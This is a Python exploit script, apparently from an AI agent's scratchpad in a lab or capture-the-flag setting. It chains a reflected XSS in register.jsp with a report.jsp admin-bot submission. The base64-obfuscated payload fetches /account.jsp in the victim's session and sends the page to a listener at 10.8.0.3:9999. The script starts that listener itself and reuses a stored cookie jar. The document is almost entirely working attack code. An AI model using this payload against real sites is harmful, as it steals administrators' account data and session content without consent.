#!/usr/bin/env python3
"""XSS attack via report + register.jsp reflected XSS."""
import base64, urllib.parse, requests, threading, time
from http.server import HTTPServer, BaseHTTPRequestHandler

LISTEN_PORT = 9999
LISTEN_HOST = '10.8.0.3'
TARGET = 'http://127.0.0.1:18080'
TARGET_EXT = 'http://10.8.0.100'
CJAR = '/tmp/claude-1000/s/017106141035/scratchpad/shop_cookies.txt'

received_data = []

class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        from urllib.parse import urlparse, parse_qs
        qs = parse_qs(urlparse(self.path).query)
        if 'd' in qs:
            try:
                decoded = base64.b64decode(qs['d'][0]).decode(errors='replace')
                received_data.append(decoded)
                print(f'[DATA] {decoded[:2000]}', flush=True)
            except:
                received_data.append(qs['d'][0])
                print(f'[RAW] {qs["d"][0][:500]}', flush=True)
        else:
            print(f'[+] GET {self.path[:200]}', flush=True)
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(b'ok')
    def log_message(self, f, *a): pass

def load_cookies():
    cookies = {}
    with open(CJAR) as f:
        for line in f:
            if line.startswith('#') or not line.strip():
                continue
            parts = line.strip().split('\t')
            if len(parts) >= 7:
                cookies[parts[5]] = parts[6]
    return cookies

# Start listener in background thread
server = HTTPServer(('0.0.0.0', LISTEN_PORT), Handler)
server.timeout = 30
t = threading.Thread(target=lambda: [server.handle_request() for _ in range(10)], daemon=True)
t.start()
print(f'[*] Listener on :{LISTEN_PORT}')

# Build XSS payload
js = f"fetch('/account.jsp').then(r=>r.text()).then(d=>{{new Image().src='http://{LISTEN_HOST}:{LISTEN_PORT}/?d='+btoa(d)}})"
b64js = base64.b64encode(js.encode()).decode()
xss_payload = f'"><img src=x onerror=eval(atob(\'{b64js}\'))>'
xss_url = f'{TARGET_EXT}/register.jsp?username={urllib.parse.quote(xss_payload)}'
print(f'[*] XSS URL ({len(xss_url)} chars)')

# Verify XSS renders
resp = requests.get(f'{TARGET}/register.jsp?username={urllib.parse.quote(xss_payload)}', timeout=10)
if 'onerror' in resp.text:
    print('[+] XSS payload renders in page')
else:
    print('[-] XSS not found in page!')

# Submit report
cookies = load_cookies()
resp = requests.post(f'{TARGET}/report.jsp',
    data={'url': xss_url, 'reason': 'other', 'details': 'x'},
    cookies=cookies, timeout=10)
if 'alert-success' in resp.text:
    print('[+] Report submitted! Waiting for admin bot...')
else:
    print(f'[-] Report failed: {"Not authenticated" if "Sign In" in resp.text else "Unknown"}')

# Wait for callback
for i in range(30):
    time.sleep(1)
    if received_data:
        print(f'\n[+] Got data after {i+1}s!')
        break

if not received_data:
    print('[-] No callback received in 30s')

server.server_close()
